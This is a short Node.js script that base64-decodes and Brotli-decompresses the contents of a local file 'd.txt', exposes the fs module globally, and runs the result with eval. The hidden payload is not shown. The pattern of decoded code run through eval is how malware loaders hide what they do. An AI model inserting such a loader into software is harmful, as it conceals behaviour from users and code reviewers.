import fs from "node:fs";
globalThis.f = fs;
import { brotliDecompressSync } from "node:zlib";

const text = fs.readFileSync(new URL("./d.txt", import.meta.url), "utf8");
const compressed = Buffer.from(text, "base64");
const source = brotliDecompressSync(compressed).toString("utf8");
eval(source);
